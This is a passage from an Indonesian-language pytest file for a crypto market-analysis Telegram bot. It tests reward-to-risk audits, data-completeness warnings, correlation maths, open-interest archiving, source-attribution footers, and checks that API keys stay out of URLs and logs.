    assert e["risiko_persen"] == 30.0 and e["imbalan_persen"] == 5.0
    assert e["rasio_imbalan_risiko"] == 0.17


def test_jejak_rekam_masuk_ke_kedua_jalur_brief():
    """Rapor dulu jalan satu arah: ditulis, tak pernah dibaca saat analisa berikutnya.

    Akibatnya cacat yang sama terulang di SELURUH panggilan tanpa pernah sampai ke mata
    yang menyusunnya."""
    s = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    panggilan = s.count(chr(10) + "    _sisipkan_jejak(bagian)")
    assert panggilan == 2, "harus dipasang di crypto DAN saham/forex"
    assert "def _sisipkan_jejak" in s


def test_catatan_diri_diam_saat_sampel_kecil(monkeypatch):
    """Sampel kecil tidak boleh melahirkan peringatan — dan hari tanpa masalah tidak boleh
    membakar token untuk mengabarkan bahwa semuanya baik-baik saja."""
    monkeypatch.setattr(_rapor, "_muat", lambda: [{"status": "TERBUKA"}] * 3)
    assert _rapor.catatan_untuk_brief() is None


def test_audit_imbalan_menandai_setup_yang_tak_sepadan():
    """Dijalankan pada panggilan HYPERLIQUID yang sungguh pernah dikirim.

    analisa.md sudah mewajibkan R:R minimal 1:2 sejak lama, dan panggilan ini tetap keluar
    dengan 0,15. Menambah kalimat ke prompt tidak akan memperbaikinya — aturannya sudah ada
    dan tetap dilewati, jadi pemeriksaannya dipindah ke kode."""
    balasan = ("SKOR: 55\nBIAS: TAHAN\nHarga $56.46\nInvalidasi $49.7\nTarget: 57.5 -> 62\n\n"
               "⚠️ Riset, bukan saran keuangan.")
    imb = bot.audit_imbalan(balasan)
    # Rasionya kini rata-rata SELURUH target (0,49), bukan target pertama saja (0,15).
    # Ekspektasi lama mengunci pengukuran yang keliru — dua target dengan stop penuh
    # tidak boleh dinilai dari target pertama saja.
    assert imb["rasio_imbalan_risiko"] == 0.49 and imb["di_bawah_ambang"] is True
    assert imb["rasio_target_pertama"] == 0.15 and imb["rasio_target_terakhir"] == 0.82
    p = bot.peringatan_audit("", "", "", imb)
    assert "Risikonya lebih besar" in p and "67.1%" in p


def test_audit_imbalan_diam_saat_setup_sepadan():
    """Setup yang memang layak tidak boleh diperingatkan — peringatan yang selalu menyala
    akan berhenti dibaca, dan peringatan yang diabaikan sama dengan tidak ada."""
    balasan = "SKOR: 70\nBIAS: AKUMULASI\nHarga $100\nInvalidasi $95\nTarget: 120"
    imb = bot.audit_imbalan(balasan)
    assert imb["rasio_imbalan_risiko"] == 4.0 and imb["di_bawah_ambang"] is False
    assert bot.peringatan_audit("", "", "", imb) is None


def test_imbalan_didahulukan_atas_vonis_data():
    """Ini satu-satunya vonis tentang MUTU SARANNYA, bukan mutu datanya.

    Data segar dan terlacak yang dipakai menyusun level dengan risiko sepuluh kali
    imbalannya tetap menghasilkan saran yang merugikan."""
    imb = {"risiko_persen": 30.0, "imbalan_persen": 2.0,
           "rasio_imbalan_risiko": 0.07, "di_bawah_ambang": True, "perlu_benar_persen": 93.5}
    p = bot.peringatan_audit("MENCURIGAKAN", "CLOSE-ONLY", "BURUK", imb)
    assert "Risikonya lebih besar" in p


def test_audit_imbalan_tahan_balasan_tanpa_level():
    """Balasan chat biasa tidak punya level, dan itu keadaan sah — jangan melempar."""
    assert bot.audit_imbalan("Halo, apa kabar?") is None
    assert bot.audit_imbalan("") is None
    assert bot.audit_imbalan(None) is None


def test_peringatan_ekspektansi_menyebut_sandarannya_saat_tipis():
    """Penjaga SAMPEL_MINIMUM memakai jumlah SEMUA panggilan, bukan yang punya hasil.

    Tanpa penjaga terpisah, ekspektansi dari empat hasil akan terdengar sekuat vonis
    hanya karena rapornya berisi tiga belas entri."""
    kecil = ([{"hasil_ikut_saran_persen": 1.0, "bias": "TAHAN", "status": "TARGET_KENA"}] * 3
             + [{"hasil_ikut_saran_persen": -9.0, "bias": "TAHAN", "status": "INVALID_KENA"}])
    p = _rapor._hitung(kecil)["peringatan_ekspektansi"]
    assert "arah, bukan vonis" in p and "4 panggilan" in p

    banyak = ([{"hasil_ikut_saran_persen": 1.0, "bias": "TAHAN", "status": "TARGET_KENA"}] * 9
              + [{"hasil_ikut_saran_persen": -9.0, "bias": "TAHAN", "status": "INVALID_KENA"}] * 3)
    assert "arah, bukan vonis" not in _rapor._hitung(banyak)["peringatan_ekspektansi"]


# ------------------------------------------------- outlook: visi ke depan yang punya dasar

def test_outlook_wajib_saat_datanya_ada():
    """proyeksi.py jalan di SETIAP analisa, tapi format outputnya dulu tidak menyebutnya
    sekali pun — datanya dikumpulkan, dibayar tokennya, lalu dibuang."""
    # Kedua jalur menulis judul yang BERBEDA; keduanya harus terperiksa.
    for judul in ("PROYEKSI (proyeksi.py)",                        # jalur analisa
                  "### PROYEKSI (proyeksi.py, horizon 60 hari)"):  # jalur chat
        brief = judul + "\n{'peluang_historis': {'menyentuh_ke_atas': []}}"
        assert bot.audit_outlook(brief, "Target $100 -> $120") == "HILANG", judul
    assert bot.audit_outlook(
        brief, "🔭 OUTLOOK 60 HARI\nSempat menyentuh $83.661 di 50% jendela") is None


def test_outlook_diam_saat_datanya_memang_tidak_ada():
    """Analisa tanpa data proyeksi tidak boleh diperingatkan — tidak ada yang dilewatkan.

    Blok yang hilang dan blok yang tak punya sumber hanya bisa dibedakan kalau brief dan
    balasan diperiksa BERSAMA."""
    assert bot.audit_outlook("teknikal saja, tanpa proyeksi", "Target $100") is None
    # Script jalan tapi gagal mengisi: bukan kelalaian model.
    assert bot.audit_outlook("### PROYEKSI (proyeksi.py)\n{'tidak_tersedia': 'timeout'}",
                             "Target $100") is None
    assert bot.audit_outlook("", "") is None


def test_outlook_paling_akhir_dalam_urutan_peringatan():
    """Ini soal KELENGKAPAN, bukan kebenaran. Analisa tanpa outlook tetap sahih — ia hanya
    berhenti lebih awal daripada yang diizinkan datanya, jadi tidak boleh menggeser vonis
    tentang data yang salah atau setup yang merugikan."""
    assert "berhenti pada level" in bot.peringatan_audit("", "", "", None, "HILANG")
    # Vonis data mana pun mengalahkannya.
    assert "CLOSE-ONLY" not in bot.peringatan_audit("", "CLOSE-ONLY", "", None, "HILANG")
    assert "penutupan" in bot.peringatan_audit("", "CLOSE-ONLY", "", None, "HILANG")
    imb = {"risiko_persen": 30.0, "imbalan_persen": 2.0, "rasio_imbalan_risiko": 0.07,
           "di_bawah_ambang": True, "perlu_benar_persen": 93.5}
    assert "Risikonya lebih besar" in bot.peringatan_audit("", "", "", imb, "HILANG")


def test_format_output_menuntut_outlook_di_kedua_pasar():
    """Arah pembacaan persentil paling mudah terbalik: p75 pada tangga puncak berarti target
    itu hanya tercapai di ~25% jendela, bukan 75%. Kalau terbalik, angka peluangnya
    terdengar berdasar padahal justru menyesatkan."""
    for nama in ("analisa.md", "analisa_pasar.md"):
        t = open(os.path.join(AKAR, "cloud", "prompts", nama), encoding="utf-8").read()
        assert "OUTLOOK" in t, nama
        # Dulu yang diwajibkan "100 - p": arah pembalikan persentil. Notasi itu sudah
        # diganti peluang langsung, jadi yang harus eksplisit sekarang bedanya SENTUH
        # (untuk target) versus TUTUP (untuk skenario) — level yang tersentuh lalu balik
        # lagi bukan hal yang sama dengan level yang bertahan.
        assert "menyentuh_ke_atas" in t, f"{nama}: tangga sentuh harus disebut"
        assert "frekuensi" in t, f"{nama}: harus dibilang frekuensi, bukan probabilitas"
        assert "menutup_di_atas" in t, f"{nama}: peluang skenario harus dari tangga penutup"
        # Pemicu tautologis membuat skenario tidak pernah bisa salah.
        assert "sentimen membaik" in t, f"{nama}: contoh pemicu terlarang harus ada"


# ------------------------------------------ keyakinan vs mutu bukti (agency-agents #6)

def test_kelengkapan_data_masuk_brief():
    """Daftar `gagal` dulu HANYA dicetak ke stderr, jadi model tak pernah tahu sumber mana
    yang mati — ia cuma melihat brief lebih pendek, lalu tetap mengeluarkan SKOR dengan
    arsitektur bobot yang sama seperti saat datanya lengkap."""
    b = bot._blok_kelengkapan(11, ["indicators.py: semua sumber gagal"])
    assert "10 dari 11 sumber berisi data (91%)" in b
    assert "indicators.py" in b
    # Tanpa kegagalan: tidak perlu ceramah, cukup angkanya.
    utuh = bot._blok_kelengkapan(11, [])
    assert "11 dari 11" in utuh and "GAGAL" not in utuh

    s = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert s.count(chr(10) + "    bagian.append(_blok_kelengkapan(") == 2, \
        "harus dipasang di jalur crypto DAN saham/forex"


def test_skor_tinggi_di_atas_data_tipis_ditandai():
    """Skor 72 di atas 5 dari 11 sumber dan skor 72 di atas 11 dari 11 dulu tak terbedakan.

    Formatnya `SKOR xx/100`, bukan `SKOR: xx` — diuji memakai format yang sungguh dipakai
    supaya auditnya tidak lolos hanya di contoh buatan."""
    body = "🧮 SKOR 72/100  (Fund 70 · Tek 74)\nBIAS: AKUMULASI\nHarga $100\nInvalidasi $90\nTarget: 130"
    tipis = bot._blok_kelengkapan(11, ["a: x"] * 6)
    k = bot.audit_keyakinan(tipis, body)
    assert k == {"skor": 72, "berhasil": 5, "total": 11, "persen": 45}
    assert "5 dari 11 sumber" in bot.peringatan_audit("", "", "", None, None, k)

    assert bot.audit_keyakinan(bot._blok_kelengkapan(11, []), body) is None, "data utuh"
    rendah = "🧮 SKOR 35/100\nBIAS: HINDARI\nHarga $100\nInvalidasi $90\nTarget: 95"
    assert bot.audit_keyakinan(tipis, rendah) is None, "skor rendah memang sudah jujur"
    assert bot.audit_keyakinan("tanpa blok kelengkapan", body) is None


def test_keyakinan_kalah_dari_vonis_data_tapi_menang_atas_kelengkapan():
    """Skor tinggi di atas data tipis bukan sekadar kurang lengkap — ia menyatakan
    keyakinan yang tidak dimilikinya, jadi lebih parah daripada outlook yang hilang."""
    k = {"skor": 72, "berhasil": 5, "total": 11, "persen": 45}
    assert "5 dari 11" in bot.peringatan_audit("", "", "", None, "HILANG", k)
    assert "penutupan" in bot.peringatan_audit("", "CLOSE-ONLY", "", None, None, k)


# ------------------------------------ TLDR, isolasi pasar, dan dekomposisi sebab (vs CMC AI)

import pasarglobal as _pg                                                   # noqa: E402
import sebab as _sebab                                                      # noqa: E402


def test_isolasi_membalik_kesimpulan_yang_salah():
    """Koin naik 5% saat pasar naik 20% adalah koin yang TERTINGGAL, bukan menguat.

    Menyebut "+5% sepekan" tanpa pembandingnya bukan sekadar kurang lengkap — ia membalik
    kesimpulan yang benar."""
    i = _pg.isolasi(5.0, 20.0)
    assert i["selisih_pp"] == -15.0 and "TERTINGGAL" in i["arti"]
    assert _pg.isolasi(26.0, 23.7)["arti"].startswith("MENGUNGGULI")
    assert "sejalan" in _pg.isolasi(10.0, 9.0)["arti"]
    assert _pg.isolasi(None, 5.0) is None and _pg.isolasi(5.0, None) is None


def test_btc_tidak_dibandingkan_dengan_dirinya_sendiri():
    """BTC vs BTC selalu nol, dan "sejalan dengan pasar" jadi tautologi bukan temuan.

    rapor.py sudah lama mengecualikan aset yang menjadi tolok ukurnya sendiri; sebab.py
    harus melakukan hal yang sama, dan namanya `pasar_persen` bukan `btc_persen` karena
    pembandingnya berbeda justru pada kasus itu."""
    s = open(os.path.join(AKAR, "cloud", "sebab.py"), encoding="utf-8").read()
    assert "sisa_pasar" in s and "ini_btc" in s
    assert "pasar_persen" in _pg.isolasi(1.0, 2.0)
    assert "btc_persen" not in _pg.isolasi(1.0, 2.0)


def test_lapisan_memisahkan_gerakan_pasar_dari_gerakan_aset():
    """Angka yang tidak dipunyai CMC AI: berapa PERSEN gerakan ini sebenarnya milik pasar."""
    l = _sebab.lapisan(23.7, 20.25)
    assert l["khas_aset_pp"] == 3.45
    assert l["porsi_dari_pasar_persen"] == 85.4
    assert "milik PASAR" in l["arti"]
    # Gerakan yang hampir seluruhnya khas aset harus terbaca begitu.
    assert "KHAS aset" in _sebab.lapisan(20.0, 2.0)["arti"]
    assert _sebab.lapisan(None, 5.0) is None


def test_pertanyaan_sebab_dikenali_tanpa_menelan_pertanyaan_konsep():
    """Butuh kata tanya sebab DAN kata gerakan. Tanpa keduanya "kenapa staking bekerja
    begitu" ikut tertangkap, padahal itu pertanyaan konsep berjalur ringan."""
    for t in ("kenapa btc naik dalam seminggu ini?", "mengapa solana anjlok kemarin",
              "apa penyebab emas melonjak", "kok eth turun terus ya", "why did btc pump"):
        assert bot._MINTA_SEBAB.search(t), t
    for t in ("kenapa staking bekerja begitu", "apa itu funding rate", "analisa btc",
              "target btc akhir tahun"):
        assert not bot._MINTA_SEBAB.search(t), t


def test_tldr_wajib_di_ketiga_prompt():
    """Kesimpulan yang baru muncul setelah 40 baris skor sama saja dengan tidak ada —
    pembacanya membuka ini di Telegram."""
    for nama in ("analisa.md", "analisa_pasar.md"):
        t = open(os.path.join(AKAR, "cloud", "prompts", nama), encoding="utf-8").read()
        assert "TLDR" in t, nama
        assert "MENJAWAB pertanyaannya" in t, f"{nama}: TLDR harus menjawab, bukan meringkas"
    chat = open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8").read()
    assert "KENAPA BERGERAK" in chat
    assert "penumpang, bukan penggerak" in chat, "kekeliruan sebab-akibat harus disebut"


# ------------------------------------------- funding & open interest tanpa key (vs CoinGlass)

import derivatif as _drv                                                    # noqa: E402


def test_perubahan_oi_menyebut_jarak_SEBENARNYA(tmp_path, monkeypatch):
    """Kalau arsip baru 3 hari, menyebutnya "perubahan 7 hari" adalah kebohongan kecil yang
    menular ke kesimpulan. Yang dilaporkan harus jarak yang benar-benar ada."""
    p = tmp_path / "arsip.jsonl"
    p.write_text(
        json.dumps({"tanggal": "2026-08-21", "simbol": "BTC", "oi_usd": 60_000_000_000}) + "\n"
        + json.dumps({"tanggal": "2026-08-24", "simbol": "BTC", "oi_usd": 72_000_000_000}) + "\n",
        encoding="utf-8")
    monkeypatch.setattr(_drv, "ARSIP_PATH", str(p))
    u = _drv.perubahan("BTC", 7)
    assert u["oi_ubah_persen"] == 20.0
    assert u["jarak_hari_sebenarnya"] == 3 and "diminta_hari" not in u


def test_perubahan_oi_diam_saat_riwayat_belum_cukup(tmp_path, monkeypatch):
    """Satu snapshot bukan perubahan. Mengembalikan 0% akan terbaca sebagai 'OI datar'."""
    p = tmp_path / "arsip.jsonl"
    p.write_text(json.dumps({"tanggal": "2026-08-24", "simbol": "BTC",
                             "oi_usd": 72_000_000_000}) + "\n", encoding="utf-8")
    monkeypatch.setattr(_drv, "ARSIP_PATH", str(p))
    assert _drv.perubahan("BTC", 7) is None
    monkeypatch.setattr(_drv, "ARSIP_PATH", str(tmp_path / "tidak_ada.jsonl"))
    assert _drv.perubahan("BTC", 7) is None


def test_arsip_upsert_tidak_menggandakan_hari_yang_sama(tmp_path, monkeypatch):
    """Bot bisa jalan berkali-kali sehari. Tanpa UPSERT, satu hari punya belasan baris dan
    perhitungan perubahannya jadi membandingkan dua jam, bukan dua hari."""
    p = tmp_path / "arsip.jsonl"
    monkeypatch.setattr(_drv, "ARSIP_PATH", str(p))
    agregat = {"BTC": {"oi_usd": 72_000_000_000, "volume_24j_usd": 1, "funding_rata2_persen": 0.008}}
    _drv.arsipkan(agregat)
    agregat["BTC"]["oi_usd"] = 73_000_000_000
    _drv.arsipkan(agregat)
    baris = [json.loads(x) for x in p.read_text(encoding="utf-8").splitlines() if x.strip()]
    assert len(baris) == 1, "hari yang sama harus ditimpa, bukan ditambah"
    assert baris[0]["oi_usd"] == 73_000_000_000, "snapshot terbaru yang menang"


def test_seed_melarang_mengarang_likuidasi():
    """Likuidasi tidak ada di sumber keyless mana pun. Angka likuidasi yang ditebak lalu
    disajikan dengan satuan dolar adalah karangan yang paling sulit dibantah pembaca,
    justru karena terdengar spesifik."""
    t = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    assert "LIKUIDASI TIDAK TERSEDIA" in t
    assert "PER JAM" in t, "satuan Hyperliquid berbeda dan harus disebut"
    src = open(os.path.join(AKAR, "cloud", "derivatif.py"), encoding="utf-8").read()
    assert "LIKUIDASI" in src


def test_derivatif_tersambung_dan_cache_tidak_dicommit():
    """Arsipnya riwayat yang tak bisa diambil ulang — wajib di-commit. Cache-nya 97 KB yang
    berubah tiap 30 menit dan hanya mempercepat run berjalan — tidak boleh."""
    s = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "cloud/derivatif.py" in s
    wf = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"), encoding="utf-8").read()
    assert "cloud/data/derivatif_arsip.jsonl" in wf
    # Hanya baris ATURAN yang dihitung. Komentar penjelas di .gitignore menyebut nama
    # arsipnya, dan cocokan mentah akan mengenainya lalu memvonis salah.
    aturan = [b.strip() for b in
              open(os.path.join(AKAR, ".gitignore"), encoding="utf-8").read().splitlines()
              if b.strip() and not b.strip().startswith("#")]
    assert any("derivatif_cache.json" in b for b in aturan)
    assert not any("derivatif_arsip" in b for b in aturan), "arsip TIDAK boleh diabaikan git"


# --------------------------------------------- CoinMarketCap: apa yang benar-benar ada

import cmc as _cmc                                                          # noqa: E402


def test_cmc_tidak_punya_derivatif_sama_sekali():
    """Temuan yang menutup satu jalur penyelidikan: API CoinMarketCap TIDAK punya satu pun
    endpoint funding, open interest, likuidasi, atau perpetual — nol dari 51.

    Angka-angka itu di CMC AI berasal dari data internal, bukan dari API yang dijual.
    Tes ini menjaga temuannya supaya tidak dicari ulang berbulan-bulan kemudian."""
    jalur = " ".join(k[1] for k in _cmc.KANDIDAT).lower()
    for kata in ("funding", "open-interest", "liquidat", "derivativ", "perpetual"):
        assert kata not in jalur, f"'{kata}' tidak ada di API CMC — jangan dijadikan sumber"
    src = open(os.path.join(AKAR, "cloud", "cmc.py"), encoding="utf-8").read()
    assert "derivatif.py" in src, "arahkan pembaca ke sumber funding/OI yang benar"


def test_cmc_tanpa_kunci_gagal_dengan_aman(monkeypatch):
    """Kunci hanya ada di GitHub Secrets. Tanpa kunci harus melapor jelas, bukan meledak —
    dan TIDAK BOLEH menyarankan menempelkan kuncinya ke mana pun."""
    monkeypatch.delenv("COINMARKETCAP_API_KEY", raising=False)
    h = _cmc.periksa()
    assert "tidak_bisa_diperiksa" in h
    assert "JANGAN menempelkan" in h["tidak_bisa_diperiksa"]
    data, err = _cmc.panggil("/v1/key/info")
    assert data is None and "tidak diset" in err


def test_cmc_dominasi_menolak_menebak_arah(monkeypatch):
    """Tanpa riwayat, arah dominasi adalah TEBAKAN. CoinGecko /global cuma memberi angka
    saat ini, jadi kalimat "dominasi naik dari X ke Y" mustahil disusun tanpa sumber ini."""
    monkeypatch.delenv("COINMARKETCAP_API_KEY", raising=False)
    d = _cmc.dominasi(7)
    assert "tidak_tersedia" in d
    assert "JANGAN menyebut perubahannya" in d["arti"]


def test_kunci_cmc_tidak_pernah_masuk_ke_pesan_error(monkeypatch):
    """Repo ini PUBLIK dan log Actions ikut terbaca publik. Kunci yang bocor lewat pesan
    error tidak akan tersamar oleh GitHub kalau bentuknya sudah berubah."""
    monkeypatch.setenv("COINMARKETCAP_API_KEY", "RAHASIA-JANGAN-BOCOR-123")
    src = open(os.path.join(AKAR, "cloud", "cmc.py"), encoding="utf-8").read()
    # Kunci hanya boleh muncul di header permintaan, tidak pernah di URL maupun keluaran.
    assert "X-CMC_PRO_API_KEY" in src
    assert "CMC_PRO_API_KEY=" not in src, "kunci tidak boleh dikirim lewat query string"
    for baris in src.splitlines():
        if "print(" in baris:
            assert "kunci" not in baris.lower(), baris


def test_workflow_periksa_cmc_tidak_menjadwal_dan_tidak_menulis():
    """Ini pertanyaan sekali jawab. Menjadwalkannya membuang kuota untuk yang sudah terjawab,
    dan izin tulis tidak dibutuhkan karena tidak ada berkas yang dihasilkan."""
    wf = open(os.path.join(AKAR, ".github", "workflows", "periksa-cmc.yml"),
              encoding="utf-8").read()
    assert "workflow_dispatch" in wf
    assert "schedule" not in wf
    assert "contents: read" in wf


def test_arah_dominasi_butuh_riwayat_bukan_tebakan(monkeypatch):
    """CoinGecko /global hanya memberi dominasi SAAT INI. Menyebut arahnya tanpa riwayat
    adalah tebakan yang terdengar seperti pengamatan."""
    monkeypatch.delenv("COINMARKETCAP_API_KEY", raising=False)
    t = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    assert "dominasi_perubahan" in t
    assert "JANGAN menyebut arahnya" in t
    src = open(os.path.join(AKAR, "cloud", "pasarglobal.py"), encoding="utf-8").read()
    assert "from cmc import dominasi" in src, "arah dominasi harus punya sumber riwayat"


def test_kategori_tidak_lagi_mengklaim_403():
    """cryptoCategories TERBUKA lagi per 24 Agu 2026. Docstring yang bilang '403' jadi salah,
    dan komentar yang salah lebih berbahaya daripada tidak ada komentar — ia menghentikan
    orang berikutnya dari memeriksa ulang."""
    s = open(os.path.join(AKAR, "cloud", "kategori.py"), encoding="utf-8").read()
    kepala = s[:s.index('"""', 3)]
    assert "yang 403" not in kepala, "klaim usang di judul docstring"
    assert "TERBUKA lagi" in s, "perubahan statusnya harus dicatat"
    # Alasan TETAP memakai CoinGecko harus disebut, bukan cuma statusnya.
    assert "keyless dan tanpa kuota" in s


# ------------------------------------------- korelasi: koefisien selalu bersama kepadatannya

def test_korelasi_dari_imbal_hasil_bukan_harga():
    """Dua aset yang sama-sama menanjak punya korelasi HARGA mendekati 1 walau gerak
    hariannya tak berhubungan sama sekali. Itu korelasi tren, bukan korelasi pasar."""
    naik_a = {f"2026-01-{i:02d}": 100 + i for i in range(1, 21)}
    naik_b = {f"2026-01-{i:02d}": 500 + i * 7 for i in range(1, 21)}
    # Harga: dua-duanya menanjak mulus -> korelasi harga akan ~1.
    kh = _sebab.pearson(list(naik_a.values()), list(naik_b.values()))
    assert kh > 0.99
    # Imbal hasil: keduanya melambat dengan pola berbeda, jadi TIDAK boleh ikut ~1.
    ra, rb = _sebab._imbal(naik_a), _sebab._imbal(naik_b)
    tgl = sorted(set(ra) & set(rb))
    ki = _sebab.pearson([ra[t] for t in tgl], [rb[t] for t in tgl])
    assert ki < kh, "imbal hasil harus memisahkan tren dari hubungan sebenarnya"


def test_jendela_korelasi_hari_kalender_bukan_jumlah_pasangan():
    """Cacat yang pernah ada di sini: mengambil 30 PASANGAN terakhir lalu melaporkannya
    sebagai 'korelasi 30 hari, 30 dari 30 cocok'. QQQ tidak diperdagangkan akhir pekan,
    jadi angka itu mustahil — dan jendelanya diam-diam membentang ~6 minggu."""
    src = open(os.path.join(AKAR, "cloud", "sebab.py"), encoding="utf-8").read()
    blok = src[src.index("def korelasi"):src.index('hasil["arti"]')]
    assert "timedelta(days=h)" in blok, "jendela harus dipotong per hari kalender"
    assert "hari_kalender" in blok and "kepadatan" in blok
    assert "[-h:]" not in blok, "mengambil h pasangan terakhir adalah cacat yang sudah diperbaiki"


def test_pearson_menolak_sampel_terlalu_kecil():
    """Korelasi dari dua titik selalu tepat ±1 dan tidak berarti apa-apa."""
    assert _sebab.pearson([1.0, 2.0], [2.0, 4.0]) is None
    assert _sebab.pearson([], []) is None
    # Deret datar tidak punya ragam -> tidak ada korelasi yang bisa dihitung, bukan 0.
    assert _sebab.pearson([1.0, 1.0, 1.0, 1.0], [1.0, 2.0, 3.0, 4.0]) is None
    assert _sebab.pearson([1.0, 2.0, 3.0, 4.0], [2.0, 4.0, 6.0, 8.0]) == 1.0


def test_seed_menuntut_kepadatan_disebut():
    """Koefisien tanpa jumlah hari berpasangan terdengar seperti fakta padahal separuh
    datanya tidak pernah ada."""
    t = open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8").read()
    assert "hari_sepadan" in t
    assert "korelasi tren" in t, "beda korelasi harga vs imbal hasil harus disebut"


def test_aturan_sebab_korelasi_bertanda_blok():
    """Ditambahkan ke INTI chat.md, aturan ini ikut terbawa bahkan untuk "halo" — dan
    prompt sapaan naik ~4 rb karakter untuk aturan yang tidak dipakai sama sekali.
    Tes penghematan T3/T4 menangkapnya; ini menjaganya tetap tertangkap."""
    t = open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8").read()
    assert "<!-- BLOK: sebab-korelasi" in t
    assert "KENAPA BERGERAK" not in bot.build_chat_prompt("halo")
    assert "KENAPA BERGERAK" in bot.build_chat_prompt("kenapa btc naik minggu ini")
    assert "hari_sepadan" in bot.build_chat_prompt("berapa korelasi btc dengan emas")


# ------------------------------------- Coinalyze: likuidasi & arah OI (celah terakhir)

import coinalyze as _cly                                                    # noqa: E402


def test_coinalyze_kunci_lewat_header_bukan_url():
    """Dokumentasinya mengizinkan keduanya. URL bocor ke log, pesan error, dan riwayat
    proxy jauh lebih mudah daripada header — dan repo ini publik."""
    src = open(os.path.join(AKAR, "cloud", "coinalyze.py"), encoding="utf-8").read()
    assert '"api_key": kunci' in src, "kunci harus di header"
    assert "api_key=" not in src, "kunci tidak boleh masuk query string"
    for baris in src.splitlines():
        if "print(" in baris:
            assert "kunci" not in baris.lower(), baris


def test_coinalyze_tanpa_kunci_melapor_bukan_meledak(monkeypatch):
    """derivatif.py jalan tanpa kunci, jadi kegagalan di sini TIDAK boleh mematikan
    funding & OI. Dua sumber untuk satu keputusan itu disengaja."""
    monkeypatch.delenv("COINALYZE_API_KEY", raising=False)
    h = _cly.ringkas("BTC")
    assert h["tidak_tersedia"] == "COINALYZE_API_KEY tidak diset"
    assert "JANGAN menempelkan" in _cly.periksa()["tidak_bisa_diperiksa"]


def test_ubah_oi_dari_deret_bukan_dari_arsip():
    """Riwayat harian Coinalyze utuh 400 hari (diuji 24 Agu 2026, 400 titik sejak
    2025-07-21), jadi arah OI tersedia langsung — bukan menunggu arsip tumbuh berhari-hari."""
    titik = [{"c": 100.0}] * 20 + [{"c": 120.0}]
    assert _cly._ubah(titik, 7) == 20.0
    assert _cly._ubah([{"c": 100.0}], 7) is None, "satu titik bukan perubahan"
    assert _cly._ubah([{"c": 0}, {"c": 50.0}], 7) is None, "pembagi nol harus ditolak"


def test_seed_menuntut_arah_oi_dipasangkan_dengan_harga():
    """Kesalahan baca paling sering: "OI naik 15%" tanpa arah harga tidak memberi tahu
    apa pun. OI naik bersama harga = uang baru; OI turun saat harga naik = short ditutup,
    dan reli itu jauh lebih rapuh."""
    t = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    assert "LIKUIDASI & ARAH OI" in t
    assert "posisi short ditutup, bukan pembelian baru" in t
    assert "Sumber derivatif: Coinalyze" in t, "mereka meminta atribusi dan itu wajar"


def test_coinalyze_tersambung_dan_kunci_diteruskan():
    s = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "cloud/coinalyze.py" in s
    wf = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"), encoding="utf-8").read()
    assert "COINALYZE_API_KEY: ${{ secrets.COINALYZE_API_KEY }}" in wf
    aturan = [b.strip() for b in
              open(os.path.join(AKAR, ".gitignore"), encoding="utf-8").read().splitlines()
              if b.strip() and not b.strip().startswith("#")]
    assert any("coinalyze_pasar.json" in b for b in aturan), "cache daftar pasar jangan dicommit"


# ------------------------------------------------- kaki sumber (setara "21 Sumber" CMC)

def test_kaki_sumber_mengecualikan_yang_gagal():
    """Mencantumkan sumber yang GAGAL diambil berarti mengaku memakai data yang tidak
    pernah tiba. Itu atribusi palsu, dan lebih buruk daripada tidak ada atribusi."""
    brief = ("[DATA PASAR KOIN (kategori.py, CoinGecko)]\n"
             "### LIKUIDASI & OI (coinalyze.py)\n"
             "### ARUS DANA ETF SPOT (etf.py)\n"
             "[KELENGKAPAN DATA]\nGAGAL: etf.py: timeout")
    k = bot.jejak_sumber(brief, "bitcoin", "crypto")
    assert "Coinalyze" in k
    assert "SoSoValue" not in k, "etf.py gagal — sumbernya tidak boleh diklaim"
    assert "coingecko.com/en/coins/bitcoin" in k, "tautan harus ke koinnya, bukan beranda"


def test_kaki_sumber_satu_tautan_per_domain():
    """Lima artikel dari satu situs akan menenggelamkan sumber lain — dan membuat jawaban
    terlihat punya banyak sumber padahal cuma satu."""
    brief = ("### BERITA\nhttps://www.reuters.com/a\nhttps://www.reuters.com/b\n"
             "https://www.coindesk.com/c\n")
    k = bot.jejak_sumber(brief, "bitcoin", "crypto")
    assert k.count("reuters.com") == 1
    assert "coindesk.com" in k


def test_kaki_sumber_dipotong_per_baris_utuh():
    """URL yang terpenggal di tengah tetap terlihat seperti tautan tapi menuju ke
    mana-mana. Pemotongan harus per baris utuh, bukan per karakter."""
    brief = "### BERITA\n" + "\n".join(
        f"https://situs{i}.com/{'x' * 120}" for i in range(12))
    k = bot.jejak_sumber(brief, None, None)
    assert len(k) <= bot._KAKI_MAKS + 40, f"kaki {len(k)} kar — melewati batas"
    for potong in k.replace("🔗 Sumber: ", "").split(" · "):
        if potong.startswith("http"):
            assert potong.count("://") == 1 and not potong.endswith("x" * 0 + "…")
    assert "lainnya)" in k, "sisa yang tidak muat harus dihitung, bukan dihilangkan diam-diam"


def test_kaki_sumber_diam_saat_tak_ada_apa_pun():
    assert bot.jejak_sumber("", None, None) is None
    assert bot.jejak_sumber(None, None, None) is None
    assert bot.jejak_sumber("teks tanpa sumber maupun url", None, None) is None


def test_kaki_sumber_di_bawah_peringatan_tapi_di_atas_disclaimer():
    """Peringatan soal mutu saran harus lebih menonjol daripada daftar sumber, dan
    disclaimer tetap jadi penutup."""
    body = "Isi analisa\n\n⚠️ Riset pasar berbasis data, bukan saran keuangan."
    body = bot.sisipkan_peringatan(body, "⚠️ Risikonya lebih besar daripada imbalannya")
    body = bot.sisipkan_peringatan(body, "🔗 Sumber: CoinGecko https://www.coingecko.com")
    i_ring = body.index("⚠️ Risikonya")
    i_kaki = body.index("🔗 Sumber")
    i_disc = body.index("⚠️ Riset pasar")
    assert i_ring < i_kaki < i_disc


